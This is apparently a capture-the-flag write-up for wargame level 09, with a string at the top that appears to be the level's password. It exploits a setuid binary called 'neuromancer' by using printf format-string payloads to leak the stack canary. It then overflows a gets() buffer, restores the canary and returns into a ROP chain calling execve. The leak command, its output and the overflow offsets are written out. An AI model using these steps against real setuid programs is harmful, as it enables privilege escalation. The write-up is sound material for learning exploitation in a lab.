# Level 09

l3w1pdvtlapo1nmo8uttd1m0pen4iiuk

## Description

```
$ ls -l
total 20
-rwsr-x--- 1 flag09 level09 16760 Jun  9 23:13 neuromancer

$ checksec neuromancer
[*] '/home/level09/neuromancer'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

## neuromancer program

### Printf format canary leak

```
echo '%6$p %7$p %8$p %9$p %10$p %11$p %12$p %13$p %14$p %15$p %16$p %17$p %18$p %19$p %20$p %21$p %22$p %23$p %24$p %25$p' | env -i /home/level09/neuromancer
```

Output :

```
[NEUROMANCER] Console handle: [NEUROMANCER] Trace echo: 0x2437252070243625 0x2520702438252070 0x2430312520702439 0x2070243131252070 0x3125207024323125 0x2434312520702433 0x2070243531252070 0x25207024363125 0x403df8 0xa284d3c87e55500 0x7fffffffecd0 %
```

So it's possible tu use printf format flag exploit.

Let's find out the size of the format string buffer:
```
printf "%0.sa" {1..80}  | env -i /home/level09/neuromancer => print 63 characters
```

So we can  assume a `0x40` buffer size.

The stack canary can be read with `%23$p`.

### gets() call

If we disasassemble the `process_input()` funtion, handles the second input :

```
Dump of assembler code for function process_input:
... PROLOGUE
   0x00000000004015e9 <+8>:	sub    $0xa0,%rsp
... CANARY SETUP
... PRINTF
   0x0000000000401622 <+65>:	lea    -0x90(%rbp),%rax
   0x0000000000401629 <+72>:	mov    %rax,%rdi
   0x000000000040162c <+75>:	call   0x401110 <gets@plt> # EXPLOIT
```

The function read with `gets()` in a buffer of size `0x80`.

## The exploit

1. leak the canary from the first input with `%23$p`.
2. overflow the second input :
   - pad until the canary offset  (`0x88`)
   - overrides the canary with the proper value
   - overrides the saved rbp address with any value (no `leave` will be called until next function because of the ROP gadgets)
   - overrides the return address with the first ROP gadget

For the ROP chain, we'll keep the `execve()` variant from the previous exercise.


